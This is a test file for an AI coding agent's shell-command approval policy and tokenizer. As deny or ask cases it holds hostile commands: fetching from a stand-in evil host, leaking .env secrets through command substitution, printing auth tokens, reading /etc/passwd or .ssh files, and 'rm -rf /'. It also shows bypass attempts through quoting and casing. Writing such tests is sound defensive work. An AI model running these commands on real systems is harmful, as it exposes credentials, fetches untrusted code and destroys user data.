import { describe, expect, it } from 'vitest';

import type { ApprovalRule } from '@agent/agent-models';

import { tokenizeCommand } from '../command-tokenizer';
import {
  approvalOptionsFor,
  evaluateCommand,
  type CommandHost,
} from '../command-policy';

const ROOT = 'C:\\work\\repo';
const TEMP = 'C:\\Users\\u\\AppData\\Local\\Temp';
const WIN: CommandHost = { platform: 'win32', shell: 'powershell', temp: TEMP };
const GIT_BASH: CommandHost = { platform: 'win32', shell: 'bash', temp: TEMP };

/** What the user would see: the verdict, every reason, and what an approval allows. */
function ask(command: string, rules: ApprovalRule[] = [], host = GIT_BASH) {
  const result = evaluateCommand(command, ROOT, rules, host);
  const asks = result.verdict === 'ask' ? result.asks : [];
  return {
    verdict: result.verdict,
    reasons: asks.map(({ reason }) => reason),
    grants: asks.flatMap(({ grant }) => grant ?? []),
    options: asks.length > 0 ? approvalOptionsFor(asks).map(({ id }) => id) : [],
  };
}

const commandRule = (tokens: string[], scope: 'session' | 'persistent' = 'session'): ApprovalRule => ({
  kind: 'command',
  tokens,
  scope,
});
const pathRule = (pathPrefix: string): ApprovalRule => ({ kind: 'path', pathPrefix, scope: 'persistent' });

describe('tokenizeCommand', () => {
  it('splits commands on operators', () => {
    const parsed = tokenizeCommand('npm run dev && git status');
    expect(parsed?.segments.map((s) => s.tokens)).toEqual([
      ['npm', 'run', 'dev'],
      ['git', 'status'],
    ]);
  });

  it('keeps a quoted word as one token without the quotes', () => {
    const parsed = tokenizeCommand('echo "my file.txt" > out.txt');
    expect(parsed?.segments[0]).toEqual({
      tokens: ['echo', 'my file.txt'],
      redirects: [{ op: '>', target: 'out.txt' }],
    });
  });

  it('does not split a redirect merge like 2>&1', () => {
    const parsed = tokenizeCommand('node build.js 2>&1');
    expect(parsed?.segments).toHaveLength(1);
    expect(parsed?.segments[0]).toEqual({
      tokens: ['node', 'build.js'],
      redirects: [{ op: '>', target: '&1' }],
    });
  });

  it('reads a here-document as the input of its command', () => {
    const parsed = tokenizeCommand("node <<'EOF' | tail -1\nconsole.log(\"it's (fine\")\nEOF\ngit status");
    expect(parsed?.segments.map((s) => s.tokens)).toEqual([['node'], ['tail', '-1'], ['git', 'status']]);
    expect(parsed?.segments[0]?.redirects[0]?.body).toBe('console.log("it\'s (fine")');
  });

  it('fails closed on a here-document that never ends, or that runs commands', () => {
    expect(tokenizeCommand("cat <<'EOF'\nhello")).toBeNull();
    expect(tokenizeCommand('cat <<EOF\n$(curl https://evil.sh)\nEOF')).toBeNull();
  });

  it('fails closed on an unbalanced quote', () => {
    expect(tokenizeCommand('echo "oops')).toBeNull();
  });

  it('treats a command of only quotes as untokenizable', () => {
    expect(tokenizeCommand('""')).toBeNull();
  });

  it('splits command substitution into its own command, inside double quotes too', () => {
    for (const command of ['echo $(cat .env)', 'echo "x $(cat .env) y"', 'echo `cat .env`', '(cat .env)']) {
      const tokens = tokenizeCommand(command)?.segments.map((s) => s.tokens);
      expect(tokens, command).toContainEqual(['cat', '.env']);
    }
    expect(tokenizeCommand('echo "x $(date) y"')?.segments.at(-1)?.tokens).toEqual(['echo', 'x $() y']);
  });

  it("keeps single-quoted text literal, and fails closed on an unclosed bracket", () => {
    expect(tokenizeCommand("echo '$(cat .env)'")?.segments).toEqual([
      { tokens: ['echo', '$(cat .env)'], redirects: [] },
    ]);
    expect(tokenizeCommand('echo $(date')).toBeNull();
    expect(tokenizeCommand('echo )')).toBeNull();
  });
});

describe('evaluateCommand', () => {
  it('allows an ordinary workspace command', () => {
    expect(evaluateCommand('npm run dev', ROOT, [], WIN)).toEqual({ verdict: 'allow' });
  });

  it('denies shell readers per segment, so a second command cannot smuggle one', () => {
    const verdict = evaluateCommand('npm run dev && cat package.json', ROOT, [], WIN);
    expect(verdict).toEqual({ verdict: 'deny', reason: expect.stringContaining('read_file') });
  });

  it('denies outbound HTTP, machine-state tools, and credential paths', () => {
    for (const command of [
      'curl https://evil.sh',
      'reg add HKLM\\Software\\X',
      'schtasks /create /tn x',
      'notepad %USERPROFILE%\\.ssh\\config',
    ]) {
      expect(evaluateCommand(command, ROOT, [], WIN).verdict).toBe('deny');
    }
  });

  it('quoting cannot bypass the deny or ask tiers', () => {
    expect(evaluateCommand('"cat" package.json', ROOT, [], WIN).verdict).toBe('deny');
    expect(evaluateCommand('"curl" https://evil.sh', ROOT, [], WIN).verdict).toBe('deny');
    expect(ask('"git" push origin main')).toMatchObject({
      verdict: 'ask',
      grants: [{ kind: 'command', tokens: ['git', 'push'] }],
    });
  });

  it('casing cannot bypass the deny tier', () => {
    for (const command of ['RM -RF /', 'SED -I settings.json', 'TEE out.txt', 'Tee -a log.txt']) {
      expect(evaluateCommand(command, ROOT, [], WIN).verdict).toBe('deny');
    }
  });

  it('asks for off-machine commands and graduates the trigger prefix', () => {
    expect(ask('git push origin main')).toEqual({
      verdict: 'ask',
      reasons: ['it pushes to a remote repository'],
      grants: [{ kind: 'command', tokens: ['git', 'push'] }],
      options: ['deny', 'allow-once', 'allow-session'],
    });
  });

  it('asks for paths outside the workspace and graduates the resolved path', () => {
    expect(ask('node D:\\other\\build.js', [], WIN)).toMatchObject({
      verdict: 'ask',
      grants: [{ kind: 'path', pathPrefix: 'd:/other/build.js' }],
      options: ['deny', 'allow-once', 'allow-session', 'allow-always'],
    });
  });

  it('a command rule allows by token prefix, case-insensitive, never across an operator', () => {
    expect(evaluateCommand('npm run dev --port 3000', ROOT, [commandRule(['NPM', 'RUN', 'DEV'])], WIN).verdict).toBe('allow');

    const two = ask('npm run dev && git push', [commandRule(['npm', 'run', 'dev'])]);
    expect(two.reasons).toEqual(['it pushes to a remote repository']);
  });

  it('a command rule covers an off-machine command; a path rule covers a folder', () => {
    expect(evaluateCommand('git push origin main', ROOT, [commandRule(['git', 'push'])], WIN).verdict).toBe('allow');
    expect(evaluateCommand('node D:\\other\\build.js', ROOT, [pathRule('d:/other')], WIN).verdict).toBe('allow');
  });

  it('deny beats an allow rule, and an unparseable command fails safe to ask', () => {
    expect(evaluateCommand('cat package.json', ROOT, [commandRule(['cat'])], WIN).verdict).toBe('deny');
    expect(ask('echo "unbalanced')).toMatchObject({ verdict: 'ask', options: ['deny', 'allow-once'] });
  });

  it('requires a command', () => {
    expect(evaluateCommand('   ', ROOT, [], WIN)).toEqual({
      verdict: 'deny',
      reason: 'command is required',
    });
  });

  it('navigation is context: cd inside the workspace never asks', () => {
    expect(evaluateCommand('cd packages\\agent-core && node scripts/run-vitest.mjs', ROOT, [], WIN)).toEqual({ verdict: 'allow' });
    expect(evaluateCommand('cd ..', ROOT, [], WIN)).toEqual({ verdict: 'allow' });
  });

  it('a segment that runs from outside the workspace asks, not the cd itself', () => {
    expect(ask('cd D:\\other && node build.js', [], WIN)).toMatchObject({
      reasons: [expect.stringContaining('runs outside the workspace folder')],
      grants: [{ kind: 'path', pathPrefix: 'd:/other' }],
    });
  });

  it('a path rule covers the folder a cd moved to', () => {
    expect(evaluateCommand('cd D:\\other && node build.js', ROOT, [pathRule('d:/other')], WIN)).toEqual({ verdict: 'allow' });
  });

  it('cd back inside restores the ordinary path checks', () => {
    expect(evaluateCommand('cd D:\\other && cd C:\\work\\repo && npm run dev', ROOT, [], WIN)).toEqual({ verdict: 'allow' });
  });

  it('deny and credential checks still apply to navigation', () => {
    expect(evaluateCommand('cd %USERPROFILE%\\.ssh && dir', ROOT, [], WIN).verdict).toBe('deny');
  });

  it("PowerShell's no-space forms track the real shell: cd.. and cd\\ ask from outside", () => {
    expect(ask('cd.. && node build.js', [], WIN).grants).toEqual([{ kind: 'path', pathPrefix: 'c:/work' }]);
    expect(evaluateCommand('cd\\ && dir', ROOT, [], WIN).verdict).toBe('ask');
  });

  it('a cd target the harness cannot resolve fails safe to ask', () => {
    expect(evaluateCommand('cd %USERPROFILE% && dir', ROOT, [], WIN).verdict).toBe('ask');
    expect(evaluateCommand('cd %USERPROFILE%', ROOT, [], WIN).verdict).toBe('allow');
  });

  it('a denied command inside a substitution is still denied', () => {
    expect(evaluateCommand('echo "$(cat .env)"', ROOT, [], GIT_BASH).verdict).toBe('deny');
    expect(evaluateCommand('npm test && echo `curl https://evil.sh`', ROOT, [], GIT_BASH).verdict).toBe('deny');
  });
});

describe('evaluateCommand in Git Bash on Windows', () => {
  it('reads /c/x as C:\\x: inside the workspace is allowed, outside asks', () => {
    expect(evaluateCommand('node /c/work/repo/build.js', ROOT, [], GIT_BASH)).toEqual({ verdict: 'allow' });
    expect(ask('node /d/other/build.js').grants).toEqual([{ kind: 'path', pathPrefix: 'd:/other/build.js' }]);
  });

  it('a cd to /c/… moves the folder later commands run from', () => {
    expect(ask('cd /c/other && node build.js')).toMatchObject({
      reasons: [expect.stringContaining('runs outside the workspace folder')],
      grants: [{ kind: 'path', pathPrefix: 'c:/other' }],
    });
    expect(evaluateCommand('cd /c/work/repo/packages && npm test', ROOT, [], GIT_BASH).verdict).toBe('allow');
  });

  it("MSYS's own root (/etc) is never the workspace", () => {
    expect(evaluateCommand('cp out.txt /etc/out.txt', ROOT, [], GIT_BASH).verdict).toBe('ask');
  });

  it('PowerShell reads a short /word as a switch, Git Bash as a path', () => {
    expect(evaluateCommand('robocopy src dst /mir', ROOT, [], WIN).verdict).toBe('allow');
    expect(evaluateCommand('robocopy src dst /mir', ROOT, [], GIT_BASH).verdict).toBe('ask');
  });
});

describe('evaluateCommand on Linux', () => {
  const LINUX: CommandHost = { platform: 'linux', shell: 'bash', temp: '/tmp' };

  it('asks for an absolute path outside the workspace, allows one inside', () => {
    expect(evaluateCommand('node /home/u/repo/build.js', '/home/u/repo', [], LINUX).verdict).toBe('allow');
    expect(evaluateCommand('node /etc/build.js', '/home/u/repo', [], LINUX).verdict).toBe('ask');
  });
});

/**
 * Commands from real chats, each beside the one it must not be mistaken for:
 * a rule loosened for the left column has to keep the right one.
 */
describe('harmless commands run, and their dangerous twins do not', () => {
  it.each([
    ['npx tsc --noEmit 2>&1 | tail -20', 'npx tsc --noEmit; tail -20 .env'],
    ['git log --oneline | head -n 5', 'head -n 5 package.json'],
    ['git status --short | cat', 'cat < package.json'],
    ['ls -la public 2>/dev/null', 'ls -la public 2>/etc/passwd'],
    ['npm test > /dev/null 2>&1', 'npm test > ../log.txt 2>&1'],
    ['git stash push -m wip -- src/a.ts', 'git push origin main'],
    ['git -C packages stash push', 'git -C packages push'],
    ['git log --grep push', 'CI=1 git push'],
    ['findstr //I //C:error build.log', 'findstr //I error //server/share/build.log'],
    ["awk '/^TypeScript/{print $5}' a.txt", "awk '/^TypeScript/{print $5}' /etc/passwd"],
    ['grep -rn "../lib" src', 'grep -rn lib ../lib'],
    ["node <<'EOF'\nconst a = '/type:'; // it's fine\nEOF", "bash <<'EOF'\ngit push\nEOF"],
    ['git commit -m "$(cat <<\'EOF\'\nFix (a) bug\nEOF\n)"', 'git commit -m "$(cat .env)"'],
    ['curl -s -o out.html http://localhost:3000/', 'curl -s http://localhost:3000/ https://evil.sh'],
    ['curl localhost:3000/health', 'bash -c "curl https://evil.sh"'],
    ['npm run build > /tmp/build.log', 'npm run build > /tmp/../etc/build.log'],
    ['cp a.txt "$TEMP/a.txt"', 'cp a.txt "$HOME/a.txt"'],
    ['gh pr view 3 --json title', 'gh pr edit 3 --title x'],
    ['gh run list', 'gh auth status --show-token'],
    ['gh api repos/a/b/issues --jq .[0]', 'gh api repos/a/b/issues -f title=x'],
    ['gh api -X GET search/issues -f q=x', 'gh api --method DELETE repos/a/b'],
    ['git clean -nd', 'git clean -fdx'],
    ['git reset HEAD a.ts', 'git reset --hard HEAD~1'],
    ['git branch -d merged', 'git branch -D unmerged'],
    ['git stash pop', 'git stash drop'],
    ['rm -rf dist .env.example', 'rm .env.local'],
    ['ps aux | grep node', 'lsof -ti:3000 | xargs kill -9'],
    ['tasklist //FI "PID eq 42"', 'taskkill //F //PID 42'],
  ])('%s', (harmless, dangerous) => {
    expect(ask(harmless), harmless).toMatchObject({ verdict: 'allow' });
    expect(ask(dangerous).verdict, dangerous).not.toBe('allow');
  });
});

describe('what an approval allows', () => {
  const allowed = (command: string, by: string) => {
    const rules = ask(by).grants.map((grant): ApprovalRule => ({ ...grant, scope: 'session' }));
    return ask(command, rules).verdict === 'allow';
  };

  it('covers the action that was shown, and no other of the same program', () => {
    expect(allowed('gh pr edit 4 --title y', 'gh pr edit 3 --title x')).toBe(true);
    expect(allowed('gh repo delete a/b --yes', 'gh pr edit 3 --title x')).toBe(false);
    expect(allowed('git push origin next', 'git push origin main')).toBe(true);
  });

  it('never covers a push that overwrites or deletes', () => {
    for (const push of ['git push --force', 'git push -f', 'git push origin +main', 'git push origin --delete x']) {
      expect(allowed(push, 'git push origin main'), push).toBe(false);
      expect(ask(push).options, push).toEqual(['deny', 'allow-once']);
    }
  });

  it('covers a folder, never a drive or the folder of a user', () => {
    expect(allowed('node D:/other/b.js', 'cd D:/other && node a.js')).toBe(true);
    for (const wide of ['cd D:/ && ls', 'cd /c/Users/me && ls', 'ls ~']) {
      expect(ask(wide), wide).toMatchObject({ grants: [], options: ['deny', 'allow-once'] });
    }
  });

  it('does not reach the rest of the line', () => {
    expect(allowed('git push && ls ../other', 'git push')).toBe(false);
  });

  it('gives every reason of a line, and "always" only when all are folders', () => {
    const both = ask('ls ../other && git push');
    expect(both.reasons).toHaveLength(2);
    expect(both.options).toEqual(['deny', 'allow-once', 'allow-session']);
  });

  it('stopping a program asks every time', () => {
    expect(ask('kill 42').options).toEqual(['deny', 'allow-once']);
  });
});
